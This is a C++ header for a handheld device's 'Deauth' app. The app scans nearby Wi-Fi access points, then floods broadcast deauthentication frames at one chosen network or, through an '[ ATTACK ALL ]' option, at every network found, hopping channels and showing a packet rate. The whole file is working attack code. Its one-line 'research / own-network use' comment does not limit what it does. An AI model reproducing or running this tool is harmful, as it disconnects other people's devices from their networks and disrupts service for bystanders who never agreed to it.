// =============================================================================
//  DeauthApp.h  -  Scan, then flood deauth frames at one target or ALL APs.
//                  (Research / own-network use.)
// =============================================================================
#pragma once
#include "core/App.h"
#include "ui/UI.h"
#include "WifiCommon.h"

class DeauthApp : public App {
public:
    DeauthApp() { title = "Deauth"; }

    void onEnter() override { if (_mode == PICK && _n == 0) doScan(); }
    void onExit()  override { WifiCtl::stop(); }

    App* tick(Btn b) override {
        if (_mode == PICK) {
            switch (b) {
                case Btn::Back:   return BACK;
                case Btn::Next:   _sel = (_sel+1) % (_n+1); markDirty(); return nullptr;
                case Btn::Alt:    doScan(); return nullptr;
                case Btn::Select: beginAttack(); markDirty(); return nullptr;
                default: return nullptr;
            }
        } else {
            if (b == Btn::Back || b == Btn::Select || b == Btn::Alt) {
                WifiCtl::stop(); _mode = PICK; markDirty(); return nullptr;
            }
            flood();
            return nullptr;
        }
    }

    void draw() override {
        if (_mode == PICK) {
            char hdr[28]; snprintf(hdr, sizeof(hdr), "Deauth (%d)", _n);
            UI::header(hdr);
            UI::listIco(_n + 1, _sel, [this](int i){
                static char r[40];
                if (i == 0) return (const char*)"[ ATTACK ALL ]";
                snprintf(r, sizeof(r), "%.14s c%d", _ap[i-1].ssid, _ap[i-1].channel);
                return (const char*)r;
            }, [](int i){ return i==0 ? Ico::Skull : Ico::Wifi; });
            UI::footer("Next", "Attack", "Rescan");
        } else {
            const Palette& p = theme();
            UI::clear();
            UI::header("Deauth ACTIVE");
            M5.Display.setTextDatum(middle_center);
            M5.Display.setFont(&fonts::Font0);
            M5.Display.setTextColor(p.text, p.bg);
            M5.Display.setTextSize(2);
            M5.Display.drawString(_all ? "ALL APs" : _ap[_sel-1].ssid, SCREEN_W/2, 46);
            M5.Display.setTextSize(1);
            char s[40];
            if (_all) snprintf(s, sizeof(s), "%d APs  %lu  ~%d/s",
                               _n, (unsigned long)_sent, _rate);
            else      snprintf(s, sizeof(s), "ch%d  %lu  ~%d/s",
                               _ap[_sel-1].channel, (unsigned long)_sent, _rate);
            M5.Display.drawString(s, SCREEN_W/2, 76);
            UI::footer("Stop", "Stop", "Stop");
        }
    }

private:
    enum Mode { PICK, ATTACK };

    void doScan() {
        UI::banner("Scanning", "looking for APs...");
        _n = WifiCtl::scan(_ap, MAX_SCAN_RESULTS);
        for (int i = 1; i < _n; ++i) {
            ApInfo k = _ap[i]; int j = i-1;
            while (j>=0 && _ap[j].rssi < k.rssi){ _ap[j+1]=_ap[j]; --j; }
            _ap[j+1]=k;
        }
        _sel = 0; markDirty();
    }

    void beginAttack() {
        if (_n == 0) return;
        _all  = (_sel == 0);
        _mode = ATTACK; _sent = 0;
        _rate = 0; _rateC = 0; _rateT = millis();
        WifiCtl::beginRaw(_all ? _ap[0].channel : _ap[_sel-1].channel);
    }

    void blast(const uint8_t* bssid) {
        static const uint8_t bcast[6] = {0xff,0xff,0xff,0xff,0xff,0xff};
        uint8_t f[26];
        int len = WifiCtl::buildDeauth(f, bssid, bcast, 7);
        if (WifiCtl::send(f, len)) { ++_sent; ++_rateC; }
        len = WifiCtl::buildDeauth(f, bssid, bcast, 1);   // + disassoc-style reason
        WifiCtl::send(f, len);
    }

    void flood() {
        if (_all) {
            for (int i = 0; i < _n; ++i) {
                WifiCtl::setChannel(_ap[i].channel);
                for (int k = 0; k < 4; ++k) blast(_ap[i].bssid);
            }
        } else {
            for (int k = 0; k < 32; ++k) blast(_ap[_sel-1].bssid);  // tight burst
        }
        uint32_t now = millis();
        if (now - _rateT >= 1000) { _rate = _rateC; _rateC = 0; _rateT = now; markDirty(); }
    }

    ApInfo _ap[MAX_SCAN_RESULTS];
    int    _n = 0, _sel = 0;
    Mode   _mode = PICK;
    bool   _all  = false;
    uint32_t _sent = 0;
    int      _rate = 0, _rateC = 0;
    uint32_t _rateT = 0;
};
